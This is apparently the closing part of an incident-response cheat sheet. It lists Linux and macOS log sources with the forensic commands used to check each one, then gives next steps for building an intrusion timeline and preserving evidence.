| Linux | journald | N/A | `journalctl -u/-k/-p`, gaps while host was up = clearing |
| Linux | auth.log / secure | N/A | Accepted / Failed password / session opened |
| Linux | wtmp / btmp, syslog / messages | N/A | `last`/`lastb` logins, cron runs, sudo, daemon errors |
| Linux | auditd | N/A | ausearch EXECVE/USER_LOGIN/AVC, auditctl -l, enabled=0 is a finding |
| macOS | Unified log | N/A | `log show`, primary source, prunes fast, collect early |
| macOS | Unified log: TCC / syspolicyd / XProtect, TCC.db | N/A | Perm allow/deny, Gatekeeper, AV, auth_value 0/2/3 |
| macOS | system.log, install.log + /var/db/receipts | N/A | sudo/ssh/su, installs, attacker packages appear here |
| macOS | wtmp, DiagnosticReports | N/A | `last` logins, crash reports |

# Next Steps for a Real Hunt

Start with Appendix A per host to build the intrusion timeline (logons, processes, connections, staged files), then pivot on every red flag: decode `-enc`/base64 blobs (PowerShell is UTF-16LE), hash and intel-check binaries, and trace each persistence hit to its origin through parents and timestamps. Correlate Appendix C event IDs across hosts for lateral movement, and archive evidence (hashed, UTC-stamped, write-protected) before touching anything. Then widen the net: replay Appendix A-C indicators across your SIEM for 30 days, hunt the *absence* of logs (cleared Security, empty history, journal gaps) as loudly as their presence, and harden exactly the gaps the attacker used, this sheet is only as good as the next hunt it enables.
